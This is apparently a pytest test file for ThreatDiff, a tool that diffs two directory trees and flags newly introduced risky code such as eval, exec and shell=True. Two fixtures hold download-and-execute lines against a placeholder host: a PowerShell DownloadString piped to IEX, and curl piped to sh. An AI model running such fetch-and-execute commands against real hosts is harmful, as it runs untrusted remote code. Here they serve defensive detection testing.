from pathlib import Path

import pytest
import threatdiff.static_analysis as static_analysis

from threatdiff.analysis_report import static_analysis_to_dict, write_static_analysis_report
from threatdiff.exceptions import StaticAnalysisError
from threatdiff.static_analysis import (
    DEFAULT_MAX_TEXT_FILE_SIZE,
    analyze_directory_changes,
)


def _write_tree(root: Path, files: dict[str, str | bytes]) -> Path:
    root.mkdir(parents=True, exist_ok=True)
    for relative, content in files.items():
        path = root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, bytes):
            path.write_bytes(content)
        else:
            path.write_text(content, encoding="utf-8")
    return root


def test_reports_only_new_rule_matches_in_modified_files(tmp_path):
    baseline = _write_tree(
        tmp_path / "baseline",
        {
            "app.py": (
                "print('start')\n"
                "eval(user_input)\n"
            )
        },
    )
    candidate = _write_tree(
        tmp_path / "candidate",
        {
            "app.py": (
                "print('start')\n"
                "eval(user_input)\n"
                "subprocess.run(command, shell=True)\n"
            )
        },
    )

    result = analyze_directory_changes(baseline, candidate)

    assert len(result.changes) == 1
    assert result.changes[0].classification == "change"
    assert result.changes[0].status == "modified"
    assert len(result.findings) == 1
    finding = result.findings[0]
    assert finding.rule_id == "TD-SHELL-001"
    assert finding.classification == "anomaly"
    assert finding.threat_assessment == "not_determined"
    assert finding.line_number == 3
    assert finding.severity == "medium"


def test_reports_increased_occurrence_count_for_existing_rule_match(tmp_path):
    baseline = _write_tree(
        tmp_path / "baseline",
        {"app.py": "eval(user_input)\n"},
    )
    candidate = _write_tree(
        tmp_path / "candidate",
        {"app.py": "eval(user_input)\neval(other_input)\n"},
    )

    result = analyze_directory_changes(baseline, candidate)

    assert len(result.findings) == 1
    assert result.findings[0].rule_id == "TD-EXEC-001"
    assert result.findings[0].line_number == 2


def test_detects_added_powershell_download_and_execution(tmp_path):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(
        tmp_path / "candidate",
        {
            "scripts/update.ps1": (
                "$client.DownloadString('https://example.invalid/payload') | "
                "IEX\n"
            )
        },
    )

    result = analyze_directory_changes(baseline, candidate)

    assert len(result.findings) == 1
    assert result.findings[0].rule_id == "TD-POWERSHELL-001"
    assert result.findings[0].severity == "high"
    assert result.findings[0].change_status == "added"


def test_detects_download_piped_to_shell(tmp_path):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(
        tmp_path / "candidate",
        {"install.sh": "curl https://example.invalid/install.sh | sh\n"},
    )

    result = analyze_directory_changes(baseline, candidate)

    assert [finding.rule_id for finding in result.findings] == ["TD-SHELL-002"]


def test_does_not_analyze_unchanged_or_removed_files(tmp_path):
    baseline = _write_tree(
        tmp_path / "baseline",
        {
            "same.py": "eval(existing)\n",
            "removed.py": "eval(removed)\n",
        },
    )
    candidate = _write_tree(
        tmp_path / "candidate",
        {"same.py": "eval(existing)\n"},
    )

    result = analyze_directory_changes(baseline, candidate)

    assert result.findings == ()
    assert {change.status for change in result.changes} == {"removed"}
    assert result.skipped_files == ()


def test_skips_unsupported_extensions(tmp_path):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(
        tmp_path / "candidate",
        {
            "image.bin": b"\x00\xff\x00",
            "notes.md": "eval(text)\n",
        },
    )

    result = analyze_directory_changes(baseline, candidate)

    assert result.findings == ()
    assert {item.path: item.reason for item in result.skipped_files} == {
        "image.bin": "unsupported_extension",
        "notes.md": "unsupported_extension",
    }


def test_skips_oversized_text_files(tmp_path):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(
        tmp_path / "candidate",
        {"app.py": "x" * (DEFAULT_MAX_TEXT_FILE_SIZE + 1)},
    )

    result = analyze_directory_changes(baseline, candidate)

    assert result.findings == ()
    assert result.skipped_files[0].reason == "file_too_large"


def test_skips_non_utf8_supported_file(tmp_path):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(tmp_path / "candidate", {"app.py": b"\xff\xfe\xfa"})

    result = analyze_directory_changes(baseline, candidate)

    assert result.findings == ()
    assert result.skipped_files[0].reason == "not_utf8_text"


@pytest.mark.parametrize("limit", [-1, True, 1.5, "10"])
def test_rejects_invalid_file_size_limit(tmp_path, limit):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(tmp_path / "candidate", {})

    with pytest.raises(ValueError, match="non-negative integer"):
        analyze_directory_changes(
            baseline,
            candidate,
            max_file_size_bytes=limit,
        )


def test_static_analysis_report_is_versioned_and_atomic(tmp_path):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(
        tmp_path / "candidate",
        {"app.py": "eval(user_input)\n"},
    )
    result = analyze_directory_changes(baseline, candidate)

    payload = static_analysis_to_dict(result)

    assert payload["tool"] == "ThreatDiff"
    assert payload["static_analysis_schema_version"] == "1.0"
    assert payload["complete"] is True
    assert payload["threat_assessment"] == "not_determined"
    assert payload["summary"]["findings"] == 1
    assert payload["findings"][0]["classification"] == "anomaly"
    assert payload["changes"][0]["classification"] == "change"

    report_path = write_static_analysis_report(result, tmp_path / "reports" / "analysis.json")
    assert report_path.exists()
    assert report_path.read_text(encoding="utf-8").endswith("\n")

def test_skips_binary_content_in_supported_text_extension(tmp_path):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(
        tmp_path / "candidate",
        {"app.py": b"print('safe')\x00\x01eval(payload)\n"},
    )

    result = analyze_directory_changes(baseline, candidate)

    assert result.findings == ()
    assert result.skipped_files[0].reason == "binary_content"


def test_rejects_candidate_changed_after_comparison(tmp_path, monkeypatch):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(
        tmp_path / "candidate",
        {"app.py": "eval(first)\n"},
    )
    candidate_file = candidate / "app.py"
    original_compare = static_analysis.compare_directories

    def compare_then_change(*args, **kwargs):
        comparison = original_compare(*args, **kwargs)
        candidate_file.write_text("eval(other)\n", encoding="utf-8")
        return comparison

    monkeypatch.setattr(static_analysis, "compare_directories", compare_then_change)

    with pytest.raises(StaticAnalysisError, match="comparison hash"):
        analyze_directory_changes(baseline, candidate)


def test_subprocess_rule_matches_nested_arguments(tmp_path):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(
        tmp_path / "candidate",
        {"runner.py": "subprocess.run(build_command(target), shell=True)\n"},
    )

    result = analyze_directory_changes(baseline, candidate)

    assert [finding.rule_id for finding in result.findings] == ["TD-SHELL-001"]


def test_detects_python_exec_builtin(tmp_path):
    baseline = _write_tree(tmp_path / "baseline", {})
    candidate = _write_tree(
        tmp_path / "candidate",
        {"runner.py": "exec(untrusted_source)\n"},
    )

    result = analyze_directory_changes(baseline, candidate)

    assert [finding.rule_id for finding in result.findings] == ["TD-EXEC-002"]

